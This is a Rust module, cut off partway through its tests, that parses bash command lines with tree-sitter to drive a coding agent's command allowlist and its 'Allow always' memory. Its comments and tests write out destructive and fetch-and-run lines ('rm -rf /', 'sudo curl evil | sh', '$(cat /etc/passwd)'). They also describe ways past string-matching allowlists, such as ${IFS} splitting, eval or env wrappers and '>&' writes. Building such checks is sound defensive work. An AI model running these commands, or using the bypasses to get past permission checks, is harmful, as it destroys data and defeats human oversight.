//! `commands_invoked` — the parsed-bash allowlist's only source of truth for "what does this
//! command line actually run, and under what structural conditions" (design.md 3.5, core spec
//! §6.2).
//!
//! Everything here walks a `tree-sitter-bash` parse tree; nothing here matches the raw string.
//! `cargo clippy`-visible acceptance criterion: no `regex`, no `str::contains`, anywhere below.
//!
//! ## Why a name is not enough (spec §6.2, Task 4 review C1–C3/I1)
//!
//! An earlier version of this module reported only the *set of program names* a command line
//! invokes (`programs_invoked`). That signature cannot express three structural facts a name-only
//! allowlist check is blind to, and the Task 4 review found all three exploitable: `env rm -rf /`
//! (`env` is an arbitrary executor — allowlisting its NAME allowlists everything it might run);
//! `PATH=. cat x` (a leading assignment rebinds what `cat` *means* before it runs — the name
//! `cat` tells you nothing about which binary executes); `echo pwned > src/main.rs` (a write
//! redirection is a sibling construct in the parse tree, not part of the command's name or
//! arguments, and mutates the workspace through a program that never itself needed a mutating
//! flag). `commands_invoked` reports one [`Command`] per `command` node instead of one bare
//! `String`, carrying exactly the structural facts `AllowlistPolicy::decide` (`policy.rs`) needs
//! to close all three: whether an assignment precedes the name, whether a write redirection
//! reaches the command, and — for the name and every argument — whether each resolved to a
//! clean literal at all.
//!
//! ## The resolution rule, and why it can never falsely `Allow`
//!
//! For each `command` node's `name` field, and for every one of its `argument` field children,
//! this module resolves to a clean literal only when doing so is a purely STRUCTURAL,
//! parse-tree-driven operation with no runtime dependency:
//!
//! - a plain `word` (`git`, `rm`, `/bin/rm`) → its raw source text, verbatim, unprocessed. In
//!   particular, a backslash inside a `word` (`g\it`) is **never** unescaped: `tree-sitter-bash`
//!   exposes no substructure distinguishing an escape from an ordinary character inside a
//!   `word` token, so hand-decoding one ourselves would mean re-implementing bash's escaping
//!   rules with ad hoc string logic — exactly the class of bug 3.5 exists to rule out. The
//!   practical effect: `g\it status` resolves to the four-byte string `"g\it"`, which matches
//!   no allowlist entry, so the call falls back to `Ask` — safe, if occasionally over-cautious
//!   about a legitimately-typed `git`.
//! - a double-quoted `string` whose children are ALL `string_content` (no `expansion` /
//!   `simple_expansion` / `command_substitution` mixed in) → the concatenation of those
//!   children's text, i.e. the string with its surrounding quotes removed and nothing else
//!   changed. This is safe specifically because quote removal, unlike escape processing, is
//!   the SAME transformation `tree-sitter-bash` itself already performed structurally (that is
//!   what makes `string_content` its own node) — we are reading the parser's own boundary, not
//!   drawing a new one. A `string` with any non-`string_content` child (`"g$X"`, `"g${X}it"`)
//!   resolves as OPAQUE (below): only the STATIC case gets this treatment.
//! - a single-quoted `raw_string` (`'rm'`) → its text with the first and last byte (the
//!   grammar-guaranteed enclosing `'` characters) removed. Single-quoted bash strings can never
//!   contain an expansion — that is a property of the bash language itself, not something this
//!   function decides — so this is unconditionally safe, unlike the backslash case above.
//! - a `number` (`3`, `-1`, `0x1f`, `10#12`) with no named child → its raw source text, verbatim,
//!   as a `word`'s is. The grammar's `number` rule has two forms. One is a single regex token with
//!   no children, so there is no expansion inside it to resolve. The other is a base prefix
//!   followed by an expansion or a command substitution (`10#${X}`, `16#$(cmd)`): a `number` node
//!   WITH that child, whose value only the runtime knows. That form is OPAQUE like a bare `${X}`
//!   (the command inside is still collected), and a `number` is a literal only when
//!   `is_literal_number` says so. (The bare `10#$X` is not a `number` at all: the grammar fails
//!   to parse it, and an unparseable command is `Ask`.) `3$x` is a `concatenation` and `$((1))` an
//!   `arithmetic_expansion`, each of which holds a `number` only as a child and stays opaque as a
//!   whole. Until the T2a brief (2026-10-06) a `number` fell into the catch-all below and made
//!   every command with a numeric argument (`head -n 3 f`, `git log -5`,
//!   `npm run dev -- --port 3000`) opaque — an unnecessary `Ask` each time, and a command that
//!   could never be remembered by "Allow always".
//! - anything else — `concatenation` (`git${IFS}status`), a bare `expansion`/`simple_expansion`
//!   (`$cmd`, `${cmd}`), a `command_substitution`/`process_substitution`/`arithmetic_expansion`
//!   used directly as a name or argument, a `string` mixing in an expansion, an `ansi_c_string`,
//!   or any other node kind — resolves OPAQUE: the node's own raw source span, quotes and all, is
//!   still recorded (in `Command::name` as `None`, or as one more entry in `Command::args`), but
//!   [`Command::opaque`] is forced `true` for the whole command. This is deliberately NOT dropped
//!   or silently coerced into something allowlistable: a raw span like `git${IFS}status` or
//!   `${cmd}` can never coincide with a plain, allowlisted program name, so this can only ever
//!   cause an unnecessary `Ask`, never a false `Allow` — and `opaque` makes that true uniformly
//!   for a non-literal ARGUMENT too (`rm "$(cat /etc/passwd)"` as an argument to an otherwise
//!   allowlisted program must not let `policy.rs` trust `args` for a subcommand check it cannot
//!   actually read).
//!
//! This same principle — never re-derive a decision from a hand-rolled scan of `command`'s raw
//! bytes — is why `eval "rm -rf /"` and `exec rm -rf /` are NOT specially unwrapped to find
//! `rm` hiding inside them. `tree-sitter-bash` has no way to know that `eval`'s string argument
//! or `exec`'s remaining words will themselves be interpreted as a command; parsing into them
//! would mean re-implementing what `eval`/`exec` do, by hand, forever incompletely. Instead,
//! `eval` and `exec` are simply reported as themselves — ordinary program names invoked with
//! arguments — and the safety property falls out of `AllowlistPolicy::v1()` (`policy.rs`) never
//! allowlisting a program that can execute a string it was merely handed as data (`eval`,
//! `exec`, `xargs`, `find` with `-exec`, `bash`/`sh -c`, `perl -e`, `python -c`, …). The same
//! reasoning covers a heredoc body (`cat <<EOF … EOF`): the grammar parses it as one opaque
//! token, not as bash, so a command hidden inside a heredoc destined for a shell that WOULD
//! interpret it (`bash <<EOF`) is invisible here too — and is caught the same way, by `bash`
//! itself never being on the v1 allowlist.
//!
//! `declaration_command` (`declare`/`export`/`local`/`readonly`) is a deliberate, documented
//! gap: it is a distinct node kind from `command`, with no `name` field, so this module does
//! not contribute an entry for the builtin keyword itself. A dangerous action smuggled through
//! one of these — `local x=$(rm -rf /)` — is still caught, because the RHS's `command_substitution`
//! contains its own nested `command` node, found by the same recursive walk regardless of what
//! ancestor node it sits under. What is lost is only the (harmless) entry for `local`/`export`
//! itself; nothing dangerous can hide behind that gap.
//!
//! ## Assignment prefixes and write redirection: also structural, also conservative
//!
//! An assignment prefix (`PATH=. cat x`) is a `variable_assignment` node that the grammar places
//! as a direct child of the SAME `command` node the name belongs to — reading it is a field
//! lookup, not a scan. `has_assignment_prefix` is `true` whenever one is present, regardless of
//! which variable is assigned or what it is assigned to: this module does not attempt to decide
//! that some assignments are harmless (`FOO=bar` looks inert until `FOO` happens to be `PATH`,
//! `LD_PRELOAD`, or a variable the allowlisted program itself special-cases) — treadmill
//! reasoning design.md 3.5 forbids for names applies identically to variables.
//!
//! Write redirection (`>`, `>>`, `&>`, `&>>`, `>|`, and — conditionally — `>&`) is read from the
//! `file_redirect` node(s) the grammar attaches either directly to a `command` (a redirect
//! written before the command name, `> file echo hi`) or to an enclosing `redirected_statement`
//! that WRAPS the command (the ordinary trailing form, `echo hi > file`, where the redirect is a
//! sibling of `command`, not a child of it). `has_write_redirection` climbs every ancestor of the
//! `command` node looking for such a `redirected_statement`, which means a command nested inside
//! a `pipeline`, `list` (`&&`/`||`/`;`), `negated_command`, or any other construct the redirect's
//! body wraps is also marked — even where real bash's redirect scoping would only apply the
//! redirect to ONE stage of a pipeline or ONE arm of a list. This is a deliberate
//! over-approximation, not a bug: it can only turn an `Allow` into an unnecessary `Ask` (a
//! command that does not actually write still gets flagged because a sibling in the same
//! statement does), never the reverse.
//!
//! `>&` is NOT a read/dup form the way `<`, `<&`, and `<<<` are — **round 2 of the adversarial
//! review found and proved this**: `n>&word` is bash's documented synonym for `n>word 2>&1`
//! whenever `word` is not a digit sequence, which is a TRUNCATING WRITE (`echo pwned >&
//! src/main.rs` truncates `src/main.rs` to `"pwned"`, confirmed against a real `bash`). Only
//! `n>&digits` (duplicate an existing fd) and `n>&-` (close a fd, no operand at all) are benign.
//! The grammar's `destination` field child is the disambiguator — a literal `number` node
//! (`is_literal_number`) is the fd case, anything else is a filename, a `number` that carries an
//! expansion (`>&16#$(cmd)`) included — so this, too, is a structural read (`file_redirect_is_
//! write`/`operand_forces_write`), never a scan of the operand's bytes. `<`, `<&`, `2>&1`
//! (read-direction — a `2>&1`'s `>&` still has a `number` operand, so it correctly resolves
//! non-write), and `<<<` remain excluded unconditionally: bash gives none of them a
//! write-to-file interpretation under any operand.

use tree_sitter::Node;

/// A single `command` node's structural facts, as read from the `tree-sitter-bash` parse tree.
/// See the module docs for the resolution discipline behind every field.
#[derive(Clone, PartialEq, Eq, Debug)]
pub struct Command {
    /// The command's own name, resolved to a clean literal — `None` when the name is an
    /// expansion, substitution, concatenation, or any other non-literal form (in which case
    /// [`Self::opaque`] is also `true`).
    pub name: Option<String>,
    /// Every argument, resolved with the same discipline as `name`. An argument that does not
    /// resolve to a clean literal is still recorded (as its raw span) but forces
    /// [`Self::opaque`] on the whole command — a subcommand rule cannot trust an argument it
    /// cannot actually read.
    pub args: Vec<String>,
    /// A `NAME=value` assignment (one or more) in this command's own parse-tree node, preceding
    /// the command name — `PATH=. cat x`. Always `false` for a command with no such prefix.
    pub has_assignment_prefix: bool,
    /// A write redirection (`>`, `>>`, `&>`, `&>>`, `>|`, or `>&FILE` — see module docs) reachable
    /// from this command, whether attached directly or through an enclosing
    /// `redirected_statement`. Never set by a read/dup redirection (`<`, `<&`, `<<<`, or `>&`
    /// with a numeric fd operand such as `2>&1`, or the close-fd form `>&-`).
    pub has_write_redirection: bool,
    /// `true` when the name, or any argument, failed to resolve to a clean literal. An opaque
    /// command can never be `Allow` — `policy.rs` enforces that unconditionally.
    pub opaque: bool,
}

/// Every command a bash command line invokes, from the PARSE TREE, never the raw string
/// (design.md 3.5: "claude-code's changelog is a graveyard of string-matching bypasses").
/// `git status && rm -rf /` yields two [`Command`]s, not one opaque string.
///
/// `None` when the command does not parse (`tree_sitter::Tree::root_node().has_error()`) — an
/// unbalanced quote, for instance. An unparseable command is `Ask`, never `Allow` (`policy.rs`):
/// it is precisely the case a string matcher would have been fooled by.
///
/// The returned list can be empty (a comment, blank input, or a `declaration_command`-only
/// line): that means "this line invokes zero external programs", not "unparseable" — the two
/// are deliberately distinguished by `Option` vs. an empty `Some`.
pub fn commands_invoked(command: &str) -> Option<Vec<Command>> {
    let mut parser = tree_sitter::Parser::new();
    parser
        .set_language(&tree_sitter_bash::LANGUAGE.into())
        .expect(
            "the tree-sitter-bash grammar must load: a failure here is a broken build, not \
                 a per-command failure",
        );
    let tree = parser.parse(command, None)?;
    if tree.root_node().has_error() {
        return None;
    }

    let mut commands = Vec::new();
    collect_commands(tree.root_node(), command, &mut commands);
    Some(commands)
}

/// Recursively visits every node in the tree — `list`, `pipeline`, `subshell`,
/// `command_substitution`, `if_statement`, `case_statement`, `for_statement`,
/// `function_definition`, an argument's nested substitution, and everything else the grammar
/// can nest a `command` inside — and records one [`Command`] per `command` node found,
/// regardless of nesting depth or which construct contains it. This is what makes
/// `git status && rm -rf /`, `(git status)`, `` `rm -rf /` ``, and
/// `git commit -m "$(rm -rf /)"` all correctly yield their inner commands without a bespoke code
/// path per syntactic construct.
fn collect_commands(node: Node, source: &str, out: &mut Vec<Command>) {
    if node.kind() == "command" {
        out.push(build_command(node, source));
    }

    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        collect_commands(child, source, out);
    }
}

/// Builds one [`Command`] from a `command` node: name, arguments, assignment prefix, and write
/// redirection, each read structurally per the module docs.
fn build_command(node: Node, source: &str) -> Command {
    let mut opaque = false;

    let name = match node.child_by_field_name("name") {
        Some(name_node) => match resolve_command_name(name_node, source) {
            Resolved::Clean(s) => Some(s),
            Resolved::Opaque(_) => {
                opaque = true;
                None
            }
        },
        // Defensive only: the grammar declares `command`'s `name` field required.
        None => {
            opaque = true;
            None
        }
    };

    let mut args = Vec::new();
    let mut arg_cursor = node.walk();
    for arg_node in node.children_by_field_name("argument", &mut arg_cursor) {
        match resolve_inner(arg_node, source) {
            Resolved::Clean(s) => args.push(s),
            Resolved::Opaque(s) => {
                opaque = true;
                args.push(s);
            }
        }
    }

    let has_assignment_prefix = {
        let mut cursor = node.walk();
        node.named_children(&mut cursor)
            .any(|c| c.kind() == "variable_assignment")
    };

    Command {
        name,
        args,
        has_assignment_prefix,
        has_write_redirection: has_write_redirection(node),
        opaque,
    }
}

/// Write-redirection operators that are **unconditionally** a write, regardless of the operand:
/// truncate (`>`), append (`>>`), redirect-both-to-file (`&>`, `&>>`), and force-overwrite past
/// `noclobber` (`>|`). `<`/`<&`/`<&-`/`>&-` are excluded — they read or duplicate/close a file
/// descriptor, never write a file, under ANY operand (module docs).
const WRITE_REDIRECT_OPS: [&str; 5] = [">", ">>", "&>", "&>>", ">|"];

/// `>&` is **conditionally** a write, and is handled separately from [`WRITE_REDIRECT_OPS`]:
/// bash defines `n>&word` as a file-descriptor duplication ONLY when `word` expands to a digit
/// sequence (or `-`, the close-fd form, which carries no `destination` child at all) — for any
/// other `word`, `n>&word` is documented as equivalent to `n>word 2>&1`, a TRUNCATING WRITE to a
/// file named `word` (independently confirmed against a real `bash`: `echo pwned >& f` truncates
/// `f` to `"pwned"`; `echo x >&2` and `echo x >&-` touch no file). The grammar's own
/// `destination` field child disambiguates: a `number` node is the fd-dup case; a `word`,
/// `string`, `concatenation`, or any other non-`number` literal is a filename — see
/// [`operand_forces_write`].
const CONDITIONAL_WRITE_OP: &str = ">&";

/// `true` when `node` (a `command`) carries a write redirection, directly or through any
/// enclosing `redirected_statement`. See the module doc comment for the deliberate
/// over-approximation through pipelines/lists/negation.
fn has_write_redirection(node: Node) -> bool {
    if node_has_write_redirect_field(node) {
        return true;
    }
    let mut current = node;
    while let Some(parent) = current.parent() {
        if parent.kind() == "redirected_statement" && node_has_write_redirect_field(parent) {
            return true;
        }
        current = parent;
    }
    false
}

/// `true` when any of `node`'s `redirect`-field children is a `file_redirect` whose operator
/// (and, for `>&`, operand) makes it a write. `herestring_redirect` (`<<<`) is never a write and
/// is skipped by construction (its own operator is a fixed token the grammar never labels
/// `file_redirect`).
fn node_has_write_redirect_field(node: Node) -> bool {
    let mut cursor = node.walk();
    node.children_by_field_name("redirect", &mut cursor)
        .any(|redirect| redirect.kind() == "file_redirect" && file_redirect_is_write(redirect))
}

/// A `file_redirect` node's operator is an unnamed (anonymous) token child whose OWN kind is
/// its literal text (`">"`, `">>"`, `"&>"`, `">&"`, …) — reading it is a node-kind comparison,
/// not a string scan of the source bytes. `>&` additionally requires inspecting the operand (see
/// [`CONDITIONAL_WRITE_OP`]).
fn file_redirect_is_write(file_redirect: Node) -> bool {
    let mut cursor = file_redirect.walk();
    let has_unconditional_write_operator = file_redirect
        .children(&mut cursor)
        .any(|child| WRITE_REDIRECT_OPS.contains(&child.kind()));
    if has_unconditional_write_operator {
        return true;
    }

    let mut op_cursor = file_redirect.walk();
    let has_dup_operator = file_redirect
        .children(&mut op_cursor)
        .any(|child| child.kind() == CONDITIONAL_WRITE_OP);
    has_dup_operator && operand_forces_write(file_redirect)
}

/// `true` when `file_redirect`'s `destination` field holds an operand that is NOT a literal
/// `number` — i.e. a filename rather than a file-descriptor digit. A `number` that carries an
/// expansion (`>&16#$(cmd)`) is not a literal ([`is_literal_number`]): bash takes whatever it
/// expands to as a file name. An empty `destination` (the close-fd form, `>&-`, which the grammar
/// gives no destination child at all) correctly yields `false` here (`Iterator::any` over an empty
/// iterator is `false`).
fn operand_forces_write(file_redirect: Node) -> bool {
    let mut cursor = file_redirect.walk();
    file_redirect
        .children_by_field_name("destination", &mut cursor)
        .any(|destination| !is_literal_number(destination))
}

/// `name_node` is a `command_name` node, which always wraps exactly one child (the grammar
/// requires it). Dispatches on that child's kind per this module's documented resolution rule.
fn resolve_command_name(name_node: Node, source: &str) -> Resolved {
    match name_node.named_child(0) {
        Some(inner) => resolve_inner(inner, source),
        // Defensive only: the grammar declares `command_name`'s child required, so this arm is
        // unreachable in practice. Fall back to the node's own span rather than panicking.
        None => Resolved::Opaque(span(name_node, source)),
    }
}

/// The result of resolving one node (a command name, or an argument) to text. `Clean` means the
/// resolution was a purely structural operation (raw word text, or quote removal on a grammar
/// boundary) with no runtime dependency; `Opaque` means the node's raw span is reported as-is
/// because no such structural resolution applies. See the module doc comment.
enum Resolved {
    Clean(String),
    Opaque(String),
}

fn resolve_inner(node: Node, source: &str) -> Resolved {
    match node.kind() {
        "word" => Resolved::Clean(span(node, source)),
        "number" if is_literal_number(node) => Resolved::Clean(span(node, source)),
        "raw_string" => {
            let raw = span(node, source);
            // Grammar-guaranteed: a `raw_string` token always begins and ends with the `'`
            // that makes it one. Not a string-match — the node KIND already told us this.
            if raw.len() >= 2 {
                Resolved::Clean(raw[1..raw.len() - 1].to_string())
            } else {
                Resolved::Clean(raw)
            }
        }
        "string" => {
            let mut cursor = node.walk();
            let named: Vec<Node> = node.named_children(&mut cursor).collect();
            if named.iter().all(|c| c.kind() == "string_content") {
                Resolved::Clean(
                    named
                        .iter()
                        .map(|c| span(*c, source))
                        .collect::<Vec<_>>()
                        .join(""),
                )
            } else {
                // An expansion or substitution lives inside this string: not statically
                // resolvable. Report the whole quoted span, unresolved (see module docs).
                Resolved::Opaque(span(node, source))
            }
        }
        // `concatenation`, `expansion`, `simple_expansion`, `command_substitution`,
        // `process_substitution`, `arithmetic_expansion`, `ansi_c_string`, and anything else:
        // opaque by construction. See the module doc comment for why this can never cause a
        // false `Allow`.
        _ => Resolved::Opaque(span(node, source)),
    }
}

fn span(node: Node, source: &str) -> String {
    source[node.byte_range()].to_string()
}

/// `true` when `node` is a `number` that is a plain literal, with nothing in it to resolve. The
/// grammar's `number` rule has two forms: one regex token (`3`, `-1`, `0x1f`, `10#12`), which has
/// no children, and a base prefix followed by an expansion or a command substitution
/// (`10#${X}`, `16#$(cmd)`), which carries that expansion as a named child and has whatever value
/// the runtime gives it. Only the first is a literal. Both places that read a `number` as one,
/// [`resolve_inner`] and [`operand_forces_write`], go through this.
fn is_literal_number(node: Node) -> bool {
    node.kind() == "number" && node.named_child_count() == 0
}

// ---- what "Allow always" remembers for a bash command ---------------------------------------

/// Programs whose arguments are themselves a command, so remembering the wrapper would remember
/// every command it can launch: `sudo rm x` and `sudo curl evil | sh` share the program `sudo`.
/// [`approval_prefix`] gives such a command no prefix at all, and it asks every time.
///
/// PROVENANCE: `AllowlistPolicy::v1`'s own reason for dropping `env` from its allowlist (`policy.rs`):
/// "with any [argument] it becomes whatever program follows it". The list is the user's ruling of
/// 2026-10-06 (the "Allow always" for bash brief, T2a): privilege wrappers (`sudo doas su`), shells
/// (`sh bash zsh fish dash ksh`), `eval exec`, and the programs that run the rest of their
/// argument list (`env xargs nohup time timeout nice command builtin watch`). Sorted, so the list
/// reads at a glance; a test pins that.
const NEVER_REMEMBERED: &[&str] = &[
    "bash", "builtin", "command", "dash", "doas", "env", "eval", "exec", "fish", "ksh", "nice",
    "nohup", "sh", "su", "sudo", "time", "timeout", "watch", "xargs", "zsh",
];

/// How many words name "the human-understandable command" for a program that takes subcommands:
/// `git` is 2 (`git push`), `npm run` is 3 (`npm run dev`), `gh` is 3 (`gh pr list`). A key is one
/// word (a program) or two (a program and its subcommand, whose arity is then 3: the third word is
/// the thing the subcommand acts on). A program that is not here has arity 1: it is its own name.
///
/// PROVENANCE: OpenCode's `ARITY` table,
/// `opencode/packages/opencode/src/permission/arity.ts` (generated there from a prompt, "the most
/// commonly used commands across many stacks and languages"), ported entry for entry for every
/// program whose arity there is 2 or 3 — 110 of its 136 — with ONE exclusion, `python` (arity 2
/// there: `python -m venv env`), which stays at arity 1 here so `python` and `python3` behave
/// alike and `python x.py` remembers `python`, as the ruling's example says. The 25 entries of
/// arity 1 are left out because absent already means 1.
///
/// Sorted by key, byte for byte (`ARITY.binary_search_by_key`); a test pins the order and that
/// every two-word key hangs off a one-word key the walk reaches first.
const ARITY: &[(&str, u8)] = &[
    ("aws", 3),
    ("az", 3),
    ("bazel", 2),
    ("brew", 2),
    ("bun", 2),
    ("bun run", 3),
    ("bun x", 3),
    ("cargo", 2),
    ("cargo add", 3),
    ("cargo run", 3),
    ("cdk", 2),
    ("cf", 2),
    ("cmake", 2),
    ("composer", 2),
    ("consul", 2),
    ("consul kv", 3),
    ("crictl", 2),
    ("deno", 2),
    ("deno task", 3),
    ("docker", 2),
    ("docker builder", 3),
    ("docker compose", 3),
    ("docker container", 3),
    ("docker image", 3),
    ("docker network", 3),
    ("docker volume", 3),
    ("doctl", 3),
    ("eksctl", 2),
    ("eksctl create", 3),
    ("firebase", 2),
    ("flyctl", 2),
    ("gcloud", 3),
    ("gh", 3),
    ("git", 2),
    ("git config", 3),
    ("git remote", 3),
    ("git stash", 3),
    ("go", 2),
    ("gradle", 2),
    ("helm", 2),
    ("heroku", 2),
    ("hugo", 2),
    ("ip", 2),
    ("ip addr", 3),
    ("ip link", 3),
    ("ip netns", 3),
    ("ip route", 3),
    ("kind", 2),
    ("kind create", 3),
    ("kubectl", 2),
    ("kubectl kustomize", 3),
    ("kubectl rollout", 3),
    ("kustomize", 2),
    ("make", 2),
    ("mc", 2),
    ("mc admin", 3),
    ("minikube", 2),
    ("mongosh", 2),
    ("mvn", 2),
    ("mysql", 2),
    ("ng", 2),
    ("npm", 2),
    ("npm exec", 3),
    ("npm init", 3),
    ("npm run", 3),
    ("npm view", 3),
    ("nvm", 2),
    ("nx", 2),
    ("openssl", 2),
    ("openssl req", 3),
    ("openssl x509", 3),
    ("pip", 2),
    ("pipenv", 2),
    ("pnpm", 2),
    ("pnpm dlx", 3),
    ("pnpm exec", 3),
    ("pnpm run", 3),
    ("podman", 2),
    ("podman container", 3),
    ("podman image", 3),
    ("poetry", 2),
    ("psql", 2),
    ("pulumi", 2),
    ("pulumi stack", 3),
    ("pyenv", 2),
    ("rake", 2),
    ("rbenv", 2),
    ("redis-cli", 2),
    ("rustup", 2),
    ("serverless", 2),
    ("sfdx", 3),
    ("skaffold", 2),
    ("sls", 2),
    ("sst", 2),
    ("swift", 2),
    ("systemctl", 2),
    ("terraform", 2),
    ("terraform workspace", 3),
    ("tmux", 2),
    ("turbo", 2),
    ("ufw", 2),
    ("vault", 2),
    ("vault auth", 3),
    ("vault kv", 3),
    ("vercel", 2),
    ("volta", 2),
    ("wp", 2),
    ("yarn", 2),
    ("yarn dlx", 3),
    ("yarn run", 3),
];

/// The table's arity for `key` (a program, or a program and its subcommand joined by one space),
/// or `None` when it has no entry.
fn table_arity(key: &str) -> Option<usize> {
    ARITY
        .binary_search_by_key(&key, |&(entry, _)| entry)
        .ok()
        .map(|index| usize::from(ARITY[index].1))
}

/// What "Allow always" would remember for `cmd`, or `None` when nothing may ever be remembered
/// for it (the user's ruling of 2026-10-06, "Prefix, this project": `git push origin main`
/// remembers `git push`; `npm run dev` remembers `npm run dev`; `python3 x.py` remembers `python3`).
///
/// **`None` — the command always asks — when**: it is [`Command::opaque`] (a name or argument that
/// is not a literal), has an assignment prefix (`FOO=1 make`) or a write redirection (`make >
/// log`); its name is not a literal; its name is one of [`NEVER_REMEMBERED`]; or the program takes
/// subcommands ([`ARITY`]) and the word that should name one is missing, empty or a flag.
///
/// **The walk.** The prefix starts as `[name]`. A program of arity 2 or 3 next needs `args[0]`, and
/// a (program, subcommand) pair of arity 3 needs `args[1]` after that — each of them a plain word,
/// never empty and never starting with `-`. A flag ahead of the subcommand
/// (`git -c core.sshCommand=evil push`) must not ride along on a remembered `git push`: the same
/// hole `AllowlistPolicy::command_is_allowed`'s `args[0]` rule closes for the built-in `git` and
/// `cargo` entries, so here it is `None`, not a prefix of `[git]`. Every word after the first is a
/// command-line word the program receives literally, so the prefix is those words verbatim.
///
/// **Matching is equality, never starts-with**: a command passes a remembered prefix only when
/// its own derived prefix is `==` to it. A remembered `git push` therefore says nothing about
/// `git pull`, and a remembered `npm run dev` nothing about `npm run build`.
///
/// **A path-qualified program** (`/bin/sh`, `/usr/bin/git`) keeps its name as typed in the prefix —
/// `/usr/bin/git push` and `git push` are different programs to the human, so they are different
/// prefixes — but the lists above read its last path segment: `/bin/sh -c ...` is a shell like `sh`,
/// and `/usr/bin/git` takes subcommands like `git`. Both only ever narrow what is remembered.
///
/// **The lists are read case-insensitively.** The default macOS file system ignores case, so
/// `BASH -c ...` and `Sudo rm x` run the real programs, and `GIT -c core.sshCommand=evil push` is
/// `git`; a case-sensitive list would remember each of them as an unlisted program of arity 1,
/// which is the broadest prefix there is. The prefix itself keeps the words as typed.
///
/// No word may hold a NUL: the pin store joins the words with one (`server::mcp_pins`), and no
/// command line can hold one anyway.
pub fn approval_prefix(cmd: &Command) -> Option<Vec<String>> {
    if cmd.opaque || cmd.has_assignment_prefix || cmd.has_write_redirection {
        return None;
    }
    let name = cmd.name.as_deref().filter(|name| !name.is_empty())?;
    let program = name.rsplit('/').next().unwrap_or(name).to_ascii_lowercase();
    if NEVER_REMEMBERED.contains(&program.as_str()) {
        return None;
    }

    let mut prefix = vec![name.to_string()];
    let mut arity = table_arity(&program).unwrap_or(1);
    let mut args = cmd.args.iter();
    while prefix.len() < arity {
        let word = args.next()?;
        if word.is_empty() || word.starts_with('-') {
            return None;
        }
        prefix.push(word.clone());
        // The pair now has an entry of its own to read ("longest matching prefix wins", as in
        // OpenCode): `git config` takes one more word, `git push` does not.
        if prefix.len() == 2
            && let Some(pair_arity) =
                table_arity(&format!("{program} {}", word.to_ascii_lowercase()))
        {
            arity = pair_arity;
        }
    }
    if prefix.iter().any(|word| word.contains('\0')) {
        return None;
    }
    Some(prefix)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::BTreeSet;

    fn set(items: &[&str]) -> BTreeSet<String> {
        items.iter().map(|s| s.to_string()).collect()
    }

    /// Every clean-literal command name in `commands_invoked(line)`, as a set — the shape the
    /// pre-amendment `programs_invoked` returned, kept as a test-only convenience so most of
    /// this module's existing coverage did not need to change shape along with the signature.
    fn names(line: &str) -> BTreeSet<String> {
        commands_invoked(line)
            .unwrap()
            .into_iter()
            .filter_map(|c| c.name)
            .collect()
    }

    /// Every command's clean name, or the placeholder `"<opaque>"` when the name did not
    /// resolve — used where a test's point is specifically that the clean name (e.g. `"git"`)
    /// is ABSENT, without needing to match the exact opaque span text.
    fn raw_names(line: &str) -> BTreeSet<String> {
        commands_invoked(line)
            .unwrap()
            .into_iter()
            .map(|c| c.name.unwrap_or_else(|| "<opaque>".to_string()))
            .collect()
    }

    /// Test 1. `git status && rm -rf /` → two commands; `a; b | c` → three; a subshell and a
    /// `$(…)` substitution each contribute theirs.
    #[test]
    fn chained_commands_yield_every_program() {
        assert_eq!(names("git status && rm -rf /"), set(&["git", "rm"]));
        assert_eq!(names("a; b | c"), set(&["a", "b", "c"]));

        // Subshell.
        assert_eq!(names("(git status)"), set(&["git"]));

        // `$(…)` substitution: the outer command's own name IS the substitution (a highly
        // unusual, but syntactically valid, line — the substitution's output would be run as a
        // command), which resolves to `None` (opaque); the walk separately finds the
        // substitution's INNER `command` node too. Both are asserted — this is the "found
        // nested, regardless of position" property, not a single blessed shape.
        let found = commands_invoked("$(git status)").unwrap();
        assert!(found.iter().any(|c| c.name.as_deref() == Some("git")));
        assert!(found.iter().any(|c| c.name.is_none() && c.opaque));

        // Backtick substitution: same treatment as `$(…)`.
        let found = commands_invoked("`rm -rf /`").unwrap();
        assert!(found.iter().any(|c| c.name.as_deref() == Some("rm")));

        // A command substitution nested inside an ordinary argument.
        assert_eq!(names(r#"git commit -m "$(rm -rf /)""#), set(&["git", "rm"]));
    }

    /// Test 2. The adversarial set. Each string is a different way of trying to defeat a naive
    /// string matcher; asserts the parser is not fooled by any of them, and specifically that
    /// `rm` is found in `echo hi; rm -rf /` and in `"rm" -rf /` — the two members of this set
    /// that actually invoke `rm` — while the other two members correctly do NOT resolve to a
    /// clean, allowlistable `"git"`.
    #[test]
    fn string_matching_bypasses_do_not_survive_the_parser() {
        // A backslash inside a `word` is never unescaped: the raw span keeps the backslash, so
        // this is NOT the clean string "git" a naive `.replace("\\", "")` would have produced —
        // and specifically, `starts_with("git")` on the raw source line ALSO would have missed
        // this, since the line's own first three bytes are "g\\i", not "git".
        assert_eq!(names(r#"g\it status"#), set(&[r"g\it"]));
        assert!(!names(r#"g\it status"#).contains("git"));

        // `${IFS}` used to hide whitespace from a source-text scan (the same mechanism as the
        // well-known `rm${IFS}-rf${IFS}/` bypass): the command name is a `concatenation`, so it
        // resolves to `None` (opaque) — not to "git" or anything on an allowlist — even though
        // a naive `starts_with("git")` check on the raw line WOULD have matched (the line's
        // first three bytes literally are "git"), which is exactly the bypass this design
        // closes.
        let found = commands_invoked("git${IFS}status").unwrap();
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name, None);
        assert!(found[0].opaque);

        // A quoted program name: quote removal IS a structural, parser-driven operation (see
        // module docs), so this DOES resolve cleanly to "rm" — proving the parser correctly
        // identifies the real program even when naive prefix/substring checks over the raw text
        // would be looking for an unquoted "rm" and could be tuned to miss the quoted form.
        assert_eq!(names(r#""rm" -rf /"#), set(&["rm"]));

        // The base case 3.5 exists for: a naive check that only looks at the first token (or a
        // `starts_with` on an allowed prefix) would see `echo` and stop; the parser finds both.
        assert_eq!(names("echo hi; rm -rf /"), set(&["echo", "rm"]));
    }

    /// Test 3. An unbalanced quote is a parse error, never a partial or best-effort result.
    #[test]
    fn unparseable_command_is_none() {
        assert_eq!(commands_invoked("git status'"), None);
        assert_eq!(commands_invoked("echo \"unterminated"), None);
    }

    // ---- over-coverage: hostile inputs the plan names explicitly (bash.rs docstring) ----

    /// `eval`/`exec` are reported as themselves, not unwrapped — see the module doc comment for
    /// why the safety property lives in `policy.rs` never allowlisting them, not here.
    #[test]
    fn eval_and_exec_are_reported_as_themselves_not_unwrapped() {
        assert_eq!(names(r#"eval "rm -rf /""#), set(&["eval"]));
        assert!(!names(r#"eval "rm -rf /""#).contains("rm"));

